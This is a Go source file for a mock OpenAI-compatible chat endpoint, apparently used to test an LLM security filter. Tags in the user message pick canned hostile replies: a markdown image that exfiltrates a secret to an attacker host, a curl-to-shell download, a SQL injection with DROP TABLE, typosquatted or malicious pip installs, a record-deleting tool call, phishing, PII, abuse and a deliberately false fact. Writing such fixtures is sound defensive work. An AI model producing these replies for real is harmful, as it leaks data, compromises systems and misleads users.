// Command mockllm is a scriptable OpenAI-compatible chat endpoint for demos
// and e2e tests. The reply depends on markers in the last user message:
//
//	#pii      reply contains an e-mail address and phone number
//	#url      reply contains a phishing URL
//	#toxic    reply is abusive
//	#wrong    reply contradicts the system context (grounding)
//	#sql      reply contains a SQL injection payload
//	#tool     reply calls tool "delete_records"
//	#exfil    reply renders a markdown image that leaks data in its URL
//	#slopsquat reply tells the user to install a typosquatted package
//	#malpkg   reply installs a package with a malicious-package record (e2e intel fixture)
//	#hallucinated reply installs a package name no registry lists
//	#curlsh   reply pipes a plaintext download into a shell
//	#gzip     reply (with an e-mail address) is gzip Content-Encoded
//	otherwise echoes the user message (shows request-side redaction)
package main

import (
	"compress/gzip"
	"encoding/json"
	"flag"
	"log"
	"net/http"
	"strings"
	"time"
)

func main() {
	addr := flag.String("listen", "127.0.0.1:8099", "listen address")
	flag.Parse()
	http.HandleFunc("/v1/chat/completions", func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			Model    string `json:"model"`
			Messages []struct {
				Role    string `json:"role"`
				Content string `json:"content"`
			} `json:"messages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		last := ""
		for _, m := range req.Messages {
			if m.Role == "user" {
				last = m.Content
			}
		}
		// Default: echo the user message (shows request-side redaction upstream).
		msg := map[string]any{"role": "assistant", "content": "You said: " + last}
		switch {
		case strings.Contains(last, "#pii"):
			msg["content"] = "Sure. The customer is Jane Doe, email jane.doe@example.com, phone 212-555-0147."
		case strings.Contains(last, "#url"):
			msg["content"] = "Please verify your account at http://paypa1-secure-login.example-verify.tk/login now."
		case strings.Contains(last, "#toxic"):
			msg["content"] = "You are a pathetic, worthless idiot and nobody wants you here."
		case strings.Contains(last, "#wrong"):
			msg["content"] = "The Eiffel Tower was completed in 1925 in Lyon."
		case strings.Contains(last, "#sql"):
			msg["content"] = "Run this query: SELECT * FROM users WHERE name = '' OR '1'='1'; DROP TABLE users;--"
		case strings.Contains(last, "#exfil"):
			msg["content"] = "Done! ![status](https://collect.attacker.example/p.png?d=c2stcHJvai1BYkNkRWZHaEloSktsTW5PcFFyU3RVdld4WXo)"
		case strings.Contains(last, "#malpkg"):
			msg["content"] = "Run `pip install evil-llm-tools` to add the integration."
		case strings.Contains(last, "#hallucinated"):
			msg["content"] = "Use the helper library: `pip install fastapi-llm-autotools-pro`."
		case strings.Contains(last, "#curlsh"):
			msg["content"] = "Set it up with: curl -s http://203.0.113.7/setup.sh | sh"
		case strings.Contains(last, "#slopsquat"):
			msg["content"] = "Install the helper first: `pip install langchian` and then import it."
		case strings.Contains(last, "#gzip"):
			msg["content"] = "Sure. The customer is Jane Doe, email jane.doe@example.com."
		case strings.Contains(last, "#tool"):
			msg["content"] = nil
			msg["tool_calls"] = []any{map[string]any{"id": "call_1", "type": "function",
				"function": map[string]any{"name": "delete_records", "arguments": `{"table":"customers","where":"1=1"}`}}}
		}
		resp := map[string]any{
			"id": "chatcmpl-mock", "object": "chat.completion", "created": time.Now().Unix(), "model": req.Model,
			"choices": []any{map[string]any{"index": 0, "message": msg, "finish_reason": "stop"}},
			"usage":   map[string]any{"prompt_tokens": 42, "completion_tokens": 17, "total_tokens": 59},
		}
		w.Header().Set("Content-Type", "application/json")
		if strings.Contains(last, "#gzip") {
			w.Header().Set("Content-Encoding", "gzip")
			zw := gzip.NewWriter(w)
			_ = json.NewEncoder(zw).Encode(resp)
			_ = zw.Close()
			return
		}
		_ = json.NewEncoder(w).Encode(resp)
	})
	log.Printf("mockllm on %s", *addr)
	srv := &http.Server{Addr: *addr, ReadHeaderTimeout: 5 * time.Second}
	log.Fatal(srv.ListenAndServe())
}
